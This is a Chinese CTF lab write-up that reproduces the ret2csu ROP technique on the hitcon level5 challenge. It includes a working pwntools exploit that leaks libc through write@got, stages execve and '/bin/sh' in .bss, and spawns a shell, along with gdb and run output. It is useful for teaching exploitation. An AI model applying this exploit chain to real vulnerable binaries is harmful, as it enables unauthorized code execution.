# 中级 ROP：ret2csu（hitcon level5）

> 本文直接使用 ctf-wiki 示例的 **hitcon level5 原版程序**，配原题对应的 glibc 2.23（Ubuntu 16.04 的 `ld-2.23.so` + `libc.so.6`），按 wiki 的“原理 → 示例 → 思考”顺序复现。仓库里原先的自建 64 位靶场已经删除。
>
> 靶场目录：[ret/hitcon-level5](../ret/hitcon-level5)（`level5`、`level5.c`、`libc.so.6`、`ld-2.23.so`、`run.sh`）
> 脚本：[src/exp_rop/ret2csu.py](../src/exp_rop/ret2csu.py)
> 文中地址、寄存器与运行输出均为本机实测。

## 一、原理

### 1.1 64 位传参的麻烦

在 64 位程序中，函数的前 6 个参数通过 `rdi、rsi、rdx、rcx、r8、r9` 传递。栈溢出只能改栈上的内容；要想改寄存器，就得在程序里找 `pop rdi; ret` 这类 gadget。

level5 本身很小，全程序扫下来只有 11 条 `pop/ret` gadget：`pop rdi` 和 `pop rsi` 还能从 csu 收尾的错位字节里凑出来，**却没有 `pop rdx`**。而 `write(fd, buf, count)`、`read(fd, buf, count)` 的第三个参数正好在 `rdx`，没有它，连“读/写多长”都指定不了。

这时候就可以借助 x64 下 `__libc_csu_init` 里的 gadget。这个函数是程序启动时用来跑 `.init_array` 里那些初始化函数的，老版本 glibc 的程序一般都会带上它。level5 是 2015 年用老工具链编译的，这个函数已经作为二进制的一部分被链接进可执行文件，所以它今天仍然带着这对 gadget（现代 glibc 2.34 删除 csu 影响的是新编译的程序，见 3.4）。

先来看一下 level5 里的这一段：

```asm
00000000004005c0 <__libc_csu_init>:
  ...
  4005f1:  test   %rbp,%rbp
  4005f4:  je     400616
  4005f6:  xor    %ebx,%ebx
  400600:  mov    %r13,%rdx
  400603:  mov    %r14,%rsi
  400606:  mov    %r15d,%edi
  400609:  call   *(%r12,%rbx,8)
  40060d:  add    $0x1,%rbx
  400611:  cmp    %rbp,%rbx
  400614:  jne    400600
  400616:  add    $0x8,%rsp
  40061a:  pop    %rbx
  40061b:  pop    %rbp
  40061c:  pop    %r12
  40061e:  pop    %r13
  400620:  pop    %r14
  400622:  pop    %r15
  400624:  ret
```

### 1.2 能利用的三段

这里我们可以利用以下几点：

- 从 `0x40061a` 一直到结尾，可以用栈上的数据控制 `rbx、rbp、r12、r13、r14、r15` 六个寄存器。
- 从 `0x400600` 到 `0x400609`，可以把 `r13` 赋给 `rdx`、把 `r14` 赋给 `rsi`、把 `r15d` 赋给 `edi`。注意这里赋给的是 `edi`：在 x86-64 下写 32 位寄存器会把高 32 位清零，所以 `rdi` 其实也是可控的，只不过只能控制低 32 位。`rdi、rsi、rdx` 正好是函数的前三个参数；如果再能控制 `r12` 与 `rbx`，就可以调用我们想调用的函数——比如令 `rbx=0`、`r12` 为函数指针所在的地址，`call [r12]` 就会调用它。
- 从 `0x40060d` 到 `0x400614`，可以控制 `rbx` 与 `rbp` 的关系为 `rbx+1 = rbp`，这样 `jne` 不成立，就不会回到 `0x400600` 继续循环。最简单的取法就是 `rbx=0、rbp=1`。

我们在 gdb 里断在 `0x400600`（条件 `r12 == write@got`）时，寄存器是：

```text
rbx=0 rbp=0x1 r12=0x601018 r13=0x8 r14=0x601018 r15=0x1
```

再单步到 `0x400609`（`call` 前）时，`r15=1`、`rdi=1`，高 32 位确实被清零了。

### 1.3 一次调用的栈布局

`OFFSET = 0x88`（`buf[0x80]` 加上保存的 `rbp`），一次 `csu()` 调用在栈上长这样（偏移相对 `buf` 起点）：

```text
偏移      内容                    说明
0x00      0x88 字节填充            buf + saved rbp
0x88      0x40061a                gadget1：pop rbx..r15 ; ret
0x90      0                       rbx = 0
0x98      1                       rbp = 1
0xa0      r12                     [r12] 才是被调用的函数
0xa8      r13                     -> rdx
0xb0      r14                     -> rsi
0xb8      r15                     -> edi（低 32 位）
0xc0      0x400600                gadget2：设参数并 call [r12]
0xc8      0x38 字节占位           add rsp,8 + 6 个 pop
0x100     last                    下一次的返回地址（main）
```

这里有两点容易忽略：

1. **`r12` 放的是“函数指针的地址”，不是函数地址**。第一阶段要调 `write`，`r12` 填 `write@got = 0x601018`；`call [0x601018]` 取出来的才是 libc 里 `write` 的真实地址。
2. **收尾固定吃掉 `0x38` 字节**：`add rsp,8` 跳过 1 个 qword，再 `pop` 六个寄存器，共 7 个 qword，之后才轮到 `ret`。

`call` 指令会自己压一个返回地址，所以被调函数返回后还能回到 csu 继续收尾，不会把我们布置的链吃掉。

## 二、示例：以 hitcon level5 原题为例

### 2.1 准备运行环境

level5 的 `PT_INTERP` 指向 `/lib64/ld-linux-x86-64.so.2`。本机是 glibc 2.39，直接运行它也能启动，但那样加载的是系统 libc，`write/execve` 的偏移和原题不一致。为了用原题对应的 2.23，本目录放了配套的 `ld-2.23.so`，运行时显式指定：

```bash
# 在仓库根目录：
bash ret/hitcon-level5/run.sh

# 或手动进入目录：
cd ret/hitcon-level5
./ld-2.23.so --library-path . ./level5
```

这样不修改原二进制的任何字节。另一种做法是 `patchelf --set-interpreter`，但那会改写二进制，本目录不采用。

`file` 与保护检查：

```text
ELF 64-bit LSB executable, x86-64, dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2, not stripped
```

```text
Arch:       amd64-64-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
Stripped:   No
```

程序为 64 位，开了 NX，没有 canary，也没有 PIE。NX 意味着不能往栈上塞 shellcode，只能走 ROP；非 PIE 意味着 gadget、GOT 的地址都固定；没有 canary 则可以一路覆盖到返回地址。（截图 1）

### 2.2 寻找程序的漏洞

`level5.c` 的内容很简单：

```c
#undef _FORTIFY_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void vulnerable_function() {
    char buf[128];
    read(STDIN_FILENO, buf, 512);
}

int main(int argc, char** argv) {
    write(STDOUT_FILENO, "Hello, World\n", 13);
    vulnerable_function();
}
```

反汇编可以确认栈帧：

```asm
0000000000400566 <vulnerable_function>:
  400566:  push   %rbp
  400567:  mov    %rsp,%rbp
  40056a:  add    $0xffffffffffffff80,%rsp   ; 开 0x80 字节
  40056e:  lea    -0x80(%rbp),%rax            ; buf = rbp-0x80
  400572:  mov    $0x200,%edx                 ; 读 512 字节
  400577:  mov    %rax,%rsi
  40057a:  mov    $0x0,%edi
  40057f:  call   400440 <read@plt>
  400585:  leave
  400586:  ret
```

缓冲区 0x80 字节，加上保存的 `rbp` 8 字节，返回地址在 `rbp+8`，所以填充长度是 `0x80 + 8 = 0x88`。`read` 允许读 512 字节，足够放下后面 0x108 字节的整条链。（截图 2）

简单浏览一下程序可以发现，它既没有 `system`，也没有 `"/bin/sh"`，所以这些都需要我们自己构造。

### 2.3 基本利用思路

基本利用思路如下：

- 利用栈溢出执行 csu，获取 `write` 函数的地址，并让程序重新执行 `main`；
- 根据泄漏的 `write` 地址计算 libc 基址，进而得到 `execve` 的地址；
- 再次利用 csu 向 `.bss` 写入 `execve` 地址和 `"/bin/sh"`，并让程序重新执行 `main`；
- 再次利用 csu 执行 `execve("/bin/sh", NULL, NULL)`，获取 shell。

这里需要解释三个“为什么”：

- **为什么不能一次调用就直接 `execve`**：一是 `execve` 的地址要泄漏后才知道；二是第一个参数只能通过 `edi` 控制低 32 位，而 libc 里的 `"/bin/sh"` 在 `0x7f...`，塞不进去。所以必须先把字符串和函数地址搬到低地址的 `.bss`。
- **为什么可以直接写 `.bss` 起点（`0x601040`）**：level5 只 import 了 `write`、`read`、`__libc_start_main`，没有 stdio 相关的 COPY 重定位，`.bss` 起点是干净的；写 16 字节也不会越过 `0x601000` 这一页。
- **为什么用 `write` 泄漏而不是 `puts`**：`write(1, addr, 8)` 输出定长 8 字节，`recvn(8)` + `u64` 能精确解析；`puts` 遇到 `\x00` 会截断，地址里出现零字节就废了。另外 `main` 自己调用过 `write@plt`，GOT 里已经是真实地址。

### 2.4 编写 exp

gadget 的地址不硬编码，而是在 `__libc_csu_init` 函数体内按机器码定位：

```python
BYTES_POP  = bytes.fromhex("5b5d415c415d415e415fc3")        # pop rbx..r15 ; ret
BYTES_CALL = bytes.fromhex("4c89ea4c89f64489ff41ff14dc")    # mov rdx,r13 ... call [r12+rbx*8]

def find_in_csu(elf, pattern, span=0x80):
    base = elf.symbols["__libc_csu_init"]
    idx = elf.read(base, span).find(pattern)
    return base + idx

pop  = find_in_csu(elf, BYTES_POP)    # 0x40061a
call = find_in_csu(elf, BYTES_CALL)   # 0x400600
```

`csu()` 与 wiki 示例同名同参数：

```python
def csu(rbx, rbp, r12, r13, r14, r15, last):
    """r12 = 被调函数槽，r13 -> rdx，r14 -> rsi，r15d -> edi。"""
    return flat(
        b"a" * OFFSET,                 # 0x88
        pop, rbx, rbp, r12, r13, r14, r15,
        call,                          # 0x400600
        b"a" * PAD_AFTER_CALL,         # 0x38
        last,                          # main
    )
```

启动进程时用原题配套的 2.23 loader：

```python
p = process([str(LOADER), "--library-path", str(LAB), str(BIN)])
```

三阶段发送：

```python
# 1. write(1, write@got, 8) 泄漏 libc
p.recvuntil(b"Hello, World\n")
p.send(csu(0, 1, elf.got["write"], 8, elf.got["write"], 1, main_addr))
leak = u64(p.recvn(8))
libc.address = leak - libc.sym["write"]
execve = libc.sym["execve"]

# 2. read(0, bss, 16)，把 execve 地址和 "/bin/sh" 写进 .bss
p.recvuntil(b"Hello, World\n")
p.send(csu(0, 1, elf.got["read"], 16, bss, 0, main_addr))
time.sleep(0.2)      # 等 csu 里的 read 阻塞住，避免这 16 字节被外层 read 抢走
p.send(p64(execve) + b"/bin/sh\x00")

# 3. execve(bss + 8, 0, 0)
p.recvuntil(b"Hello, World\n")
p.send(csu(0, 1, bss, 0, 0, bss + 8, main_addr))
p.interactive()
```

第 2 阶段的 `sleep` 是必要的：外层的 `read(0, buf, 0x200)` 一次最多吃 0x200 字节，如果 16 字节发得太早，可能被外层 `read` 一并吞进栈里，之后内层 `read` 就永远等不到数据。等内层 `read` 阻塞住再发，才能确保 `execve` 地址落在 `bss`、`"/bin/sh"` 落在 `bss+8`。（截图 3、截图 4）

### 2.5 运行结果

```text
[*] gadget1=0x40061a  gadget2=0x400600  main=0x400587  bss=0x601040
[+] Starting local process '.../ret/hitcon-level5/ld-2.23.so': pid 6093
[+] write 真实地址 = 0x74cf3f4f7280
[+] libc 基址 = 0x74cf3f400000  execve = 0x74cf3f4cc770
uid=1000(chenzhiwei) gid=1000(chenzhiwei) groups=1000(chenzhiwei),4(adm),24(cdrom),...
```

ASLR 每次不同，上面是其中一次。2.23 libc 的符号偏移：`write = 0xf7280`、`execve = 0xcc770`；基址 `0x74cf3f400000` 页对齐，说明算对了。验证时把 `p.interactive()` 换成发送 `id; echo LEVEL5_OK; exit`，其余三阶段与脚本完全一致，`LEVEL5_OK` 用于断言确实拿到了 shell，进程退出码为 0。（截图 5）

### 2.6 用 gdb 复核寄存器与栈布局

只发第一阶段 payload，在 gadget2 入口下断点。这里为了简单，直接用系统 loader 启动 level5（gdb 只看 csu 的寄存器，libc 版本不影响）：

```bash
gdb -q ret/hitcon-level5/level5 \
  -ex 'set pagination off' \
  -ex 'break *0x400600 if $r12 == 0x601018' \
  -ex 'run < /tmp/l5_stage1.bin' \
  -ex 'info registers rbx rbp r12 r13 r14 r15' \
  -ex 'x/8gx $rsp' \
  -ex 'break *0x400609 if $r12 == 0x601018' \
  -ex 'continue' \
  -ex 'info registers r15 rdi'
```

输出：

```text
Breakpoint 1, 0x0000000000400600 in __libc_csu_init ()
rbx            0x0                 0
rbp            0x1                 0x1
r12            0x601018            6295576
r13            0x8                 8
r14            0x601018            6295576
r15            0x1                 1
0x7fffffffe638: 0x6161616161616161  0x6161616161616161
0x7fffffffe648: 0x6161616161616161  0x6161616161616161
0x7fffffffe658: 0x6161616161616161  0x6161616161616161
0x7fffffffe668: 0x6161616161616161  0x0000000000400587

Breakpoint 2, 0x0000000000400609 in __libc_csu_init ()
r15            0x1                 1
rdi            0x1                 1
```

寄存器与布局一致；`rsp` 处是 7 个 `0x61`（`0x38` 字节占位）再跟 `main` 的 `0x400587`；`0x400609`（`call` 前）处 `rdi=1`，说明高 32 位确实被清零了。（截图 6）

## 三、思考

### 3.1 如果可输入的字节数更少

一次 csu 调用要 `0x108` 字节；level5 的 `read` 给了 512 字节，所以一包够用。如果题目允许的输入更小，可以按 wiki 的思路压缩：

- **提前控制 `rbx` 与 `rbp`**：如果 `rbx/rbp` 已经是 0/1，就可以从 gadget1 的中间 `0x40061c`（`pop r12`）进入，跳过 `rbx、rbp` 两个槽，省掉 16 字节。前提是这两个寄存器已经由上一次调用摆好。
- **多次利用**：把两段 gadget 拆到两次触发里使用，减少单次 payload 长度。条件比较严格：漏洞可以被多次触发，且两次触发之间程序没有修改 `r12` 到 `r15`。

### 3.2 错位取 gadget

`__libc_csu_init` 的收尾字节是：

```text
0x40061a: 5b 5d 41 5c 41 5d 41 5e 41 5f c3
          pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
```

从中间错位进去，可以得到：

| 入口 | 机器码 | 反汇编 |
| --- | --- | --- |
| `0x40061f`（+5） | `5d 41 5e 41 5f c3` | `pop rbp ; pop r14 ; pop r15 ; ret` |
| `0x400621`（+7） | `5e 41 5f c3` | `pop rsi ; pop r15 ; ret` |
| `0x400623`（+9） | `5f c3` | `pop rdi ; ret` |

这和 wiki gadget 一节里 `0x40061f`、`0x400621`、`0x40061a+9` 的说法完全一致。用 ROPgadget 扫，level5 一共 11 条 `pop/ret` gadget，能取到 `pop rdi`、`pop rsi`，但**没有 `pop rdx`，也没有 `syscall`**——所以还是要靠 csu 来一次性设置三个参数。（截图 7）

### 3.3 原题环境与 loader

- level5 的 `PT_INTERP` 是 `/lib64/ld-linux-x86-64.so.2`。要用原题的 2.23 libc，必须显式用配套的 `ld-2.23.so` 启动，或者 `patchelf --set-interpreter`。
- 只 `LD_PRELOAD=./libc.so.6` 通常不行：2.23 的 libc 和 2.39 的 loader 不匹配，会报符号版本错误。
- 本目录的 `libc.so.6` 与 Ubuntu 16.04 `libc6_2.23-0ubuntu9` 包里的 `libc-2.23.so` 完全一致（sha256 相同），`ld-2.23.so` 也来自同一个包；具体校验值见 `ret/hitcon-level5/README.md`。
- 如果只是想“跑起来”，用系统 loader 也能启动原版 level5，但偏移要按系统 glibc 算；本仓库选择原题的 2.23，是为了和 wiki 示例、以及 `write=0xf7280`、`execve=0xcc770` 这些偏移对齐。

### 3.4 现代工具链的几个坑

- **glibc 2.34 起删除了 `__libc_csu_init`**，现代工具链编出来的新程序没有这对 gadget；但 level5 里的 csu 是当年链接进**可执行文件**的，所以原版二进制今天仍然带着它。受影响的只是新编译的程序。
- **两代编译器的寄存器分配是反的**：老版（level5、wiki 示例）是 `r13→rdx`、`r14→rsi`、`r15d→edi`、`call [r12+rbx*8]`；现代 gcc 若仍生成该函数，则是 `r14→rdx`、`r13→rsi`、`r12d→edi`、`call [r15+rbx*8]`。不要凭记忆套参数顺序，脚本里按机器码定位 gadget 就是这个原因。
- **`.bss` 起点是否可用要看程序用不用 stdio**：level5 只调用 `write/read`，`.bss` 起点 `0x601040` 是干净的；如果程序用了 `printf/puts` 并产生 `stdout/stdin` 的 COPY 重定位，就不能直接写 `.bss` 起点。
- **Full RELRO / PIE / canary**：任何一项都会让这条链更难或直接失效；level5 恰好是 Partial RELRO + 非 PIE + 无 canary。

## 四、参考与环境

- CTF Wiki：中级 ROP（ret2csu）—— https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/
- 示例题目：hitcon level5 —— https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2__libc_csu_init/hitcon-level5
- pwntools 文档 —— https://docs.pwntools.com/

复现命令：

```bash
bash ret/hitcon-level5/run.sh              # 用 2.23 loader 运行原版 level5
.venv/bin/python src/exp_rop/ret2csu.py     # 运行 exploit，进入 shell 后执行 id
```

## 附录：实验截图清单

> 编号接着上一版文档的 11–17，如果报告里已有别的编号，把文件名整体替换掉即可。

> **【截图 1】原版 level5 与保护检查**
>
> 采集命令：`file ret/hitcon-level5/level5`、`.venv/bin/pwn checksec ret/hitcon-level5/level5`、`printf '' | bash ret/hitcon-level5/run.sh`
>
> 画面应包含：`interpreter /lib64/ld-linux-x86-64.so.2`、`not stripped`，以及 `Partial RELRO / No canary found / NX enabled / No PIE (0x400000)`，最后能看到 `Hello, World`。
>
> 待插入：`images/11_ret2csu_checksec.png`

> **【截图 2】level5.c 与 vulnerable_function 反汇编**
>
> 采集命令：`cat ret/hitcon-level5/level5.c`、`objdump -d ret/hitcon-level5/level5 --disassemble=vulnerable_function`
>
> 画面应包含：`char buf[128]`、`read(..., 512)`，以及 `sub 0x80`、`lea -0x80(%rbp)`、`mov $0x200,%edx`、`call read@plt`、`leave`、`ret`。
>
> 待插入：`images/12_ret2csu_vuln.png`

> **【截图 3】__libc_csu_init 反汇编与两段 gadget**
>
> 采集命令：`objdump -d ret/hitcon-level5/level5 --disassemble=__libc_csu_init`
>
> 画面应包含：`400600` 起的 `mov rdx,r13 / mov rsi,r14 / mov edi,r15d / call *(%r12,%rbx,8)`，以及 `40061a` 起的 6 个 `pop` 和 `ret`。
>
> 待插入：`images/13_ret2csu_csu.png`

> **【截图 4】三阶段泄漏 libc**
>
> 采集命令：`.venv/bin/python src/exp_rop/ret2csu.py`
>
> 画面应包含：`gadget1=0x40061a  gadget2=0x400600  main=0x400587  bss=0x601040`，以及 `write 真实地址 = 0x...`、`libc 基址 = 0x...  execve = 0x...`。
>
> 待插入：`images/14_ret2csu_leak.png`

> **【截图 5】拿到 shell**
>
> 采集命令：`.venv/bin/python src/exp_rop/ret2csu.py`，进入交互后执行 `id`
>
> 画面应包含：三阶段的日志（gadget 地址、`write 真实地址`、`libc 基址`），以及 `uid=1000(...)` 的回显。
>
> 待插入：`images/15_ret2csu_shell.png`

> **【截图 6（可选）】gdb 复核 gadget2 入口**
>
> 采集命令：`gdb -q ret/hitcon-level5/level5 -ex 'b *0x400600 if $r12 == 0x601018' -ex 'run < /tmp/l5_stage1.bin' -ex 'info registers rbx rbp r12 r13 r14 r15' -ex 'x/8gx $rsp'`
>
> 画面应包含：`rbx=0 rbp=0x1 r12=0x601018`，以及 `x/8gx $rsp` 里 7 个 `0x61` 后接 `0x400587`。
>
> 待插入：`images/16_ret2csu_gdb.png`

> **【截图 7（可选）】gadget 盘点**
>
> 采集命令：`.venv/bin/ROPgadget --binary ret/hitcon-level5/level5 --only 'pop|ret'`
>
> 画面应包含：`pop rdi ; ret`（0x400623）、`pop rsi ; pop r15 ; ret`（0x400621），以及整屏没有 `pop rdx`。
>
> 待插入：`images/17_ret2csu_ropgadget.png`
